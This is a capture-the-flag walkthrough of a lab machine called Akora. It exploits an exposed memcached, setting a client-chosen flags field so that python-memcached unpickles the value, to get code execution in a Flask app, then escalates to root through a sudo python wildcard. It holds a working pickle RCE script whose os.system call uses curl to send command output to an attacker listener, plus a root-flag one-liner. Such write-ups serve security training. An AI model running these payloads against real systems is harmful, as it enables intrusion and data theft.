![cover](images/akora/cover.jpg)

## Overview

<strong>Difficulty:</strong> not listed (web + boot2root) | <strong>OS:</strong> Linux | <strong>Points:</strong> not listed

Akora is a small Flask app on port 1337 and an exposed memcached on 11211. The app stores a per-IP note in memcached and reads it on every page render with python-memcached. Values stored with flags=1 are unpickled on read. The memcached flags field is client controlled, so we can store a pickle and get code execution. Root comes from a sudo wildcard on a directory the app user owns. Both flags.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.x.x
PORT     STATE SERVICE
1337/tcp  open  unknown
11211/tcp open  memcache
```

<strong>Download:</strong> [pickle_rce.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/akora/pickle_rce.py)

Two ports. 1337 is Flask/Werkzeug 3.1.9. 11211 is memcached, and it is reachable from our position. The app has only two routes. `/` renders the per-IP note. `/api/now` is a clock endpoint and a decoy.

```bash
$ curl -s http://target:1337/
SOMETHING
```

There are no cookies. Identity is remote_addr only. There are no other routes to test, and there is no SSTI. Autoescape is on. The memcached instance is the interesting service.

## Memcached and the note key

The key per IP is `flask_cache_<ip>`. On the first visit the app writes a default note, SOMETHING, for our address. python-memcached stores each value with a flags field. On read, flags decide how the bytes are handled. flags=0 and 16 are returned as raw text, and the page shows the bytes repr. flags=1 is the pickle path, the client calls pickle.loads on the value. flags=2 is the integer path, and a non-integer value causes a 500. The set command lets the client choose the flags field. That is the bug.

## Foothold: pickle through memcached

We do not need a shell on the box. We need our IP as the app sees it, because that is the key. The lab tunnel gives us 10.10.0.186, the address the app sees, so that is the key. We generate a pickle whose `__reduce__` returns `os.system` with a curl exfil command.

```bash
#!/usr/bin/env python3
import pickle, os, socket, sys

TARGET = sys.argv[1] if len(sys.argv) > 1 else "TARGET"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 11211
YOUR_IP = sys.argv[3] if len(sys.argv) > 3 else "10.10.0.186"

class RCE:
    def __reduce__(self):
        return (os.system, (f'id | curl -s -X POST --data-binary @- http://{YOUR_IP}:8899/x',))

payload = pickle.dumps(RCE())
s = socket.create_connection((TARGET, PORT))
s.sendall(f"set flask_cache_{YOUR_IP} 1 0 {len(payload)}\r\n".encode() + payload + b"\r\n")
print(s.recv(200).decode())
s.close()
```

The set command is the raw memcached protocol: key, flags, exptime, length. We set flags to 1 and the length to the pickle size. Then we request the page. The app reads the key, sees flags=1, and unpickles. `os.system` runs. Our listener on 8899 receives the output of `id`.

```bash
uid=1000(akora)
```

We have command execution as akora. The app directory is /app. With command execution as akora, we read `/home/akora/user.txt` through the same channel. The output is the user flag.

```bash
nestcon{akora_user_6e97ec8c5028}
```

Operational notes. flags=0 and 16 give a plain value and the page renders it as bytes, which confirms the key without code execution. flags=2 tries to coerce the value to an int and returns a 500. If the key does not match your source IP, the app writes a fresh default note on the next visit and your payload never runs.

## Privilege Escalation: sudo python wildcard

The RCE channel is our shell. We run commands the same way, and the output goes to the listener. sudo -l gives one rule.

```bash
(root) NOPASSWD: /usr/bin/python3 /opt/akora/*.py
```

/opt/akora is owned by akora. We can create any .py file there, and the rule runs it as root. We write a small script that copies the root flag to /tmp and makes it readable.

```bash
$ echo "import os; os.system('cat /root/root.txt > /tmp/rf; chmod 644 /tmp/rf')" > /opt/akora/x.py
$ sudo python3 /opt/akora/x.py
$ cat /tmp/rf
nestcon{akora_root_8bbd327895e1}
```

<strong>Download:</strong> [x.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/akora/x.py)

Both flags. The wildcard is the bug. The rule trusts every .py file in a directory the unprivileged user controls.

## Attack chain

```bash
nmap --> 1337 Flask, 11211 memcached
  |
  v
GET / --> per-IP note key flask_cache_<ip> in memcached
  |
  v
raw memcached set with flags=1 + pickle --> python-memcached unpickles
  |
  v
os.system --> id and flag exfil to listener --> user flag
  |
  v
sudo -l --> (root) NOPASSWD: /usr/bin/python3 /opt/akora/*.py
  |
  v
/opt/akora is akora owned --> evil .py --> sudo python3 --> root flag
```
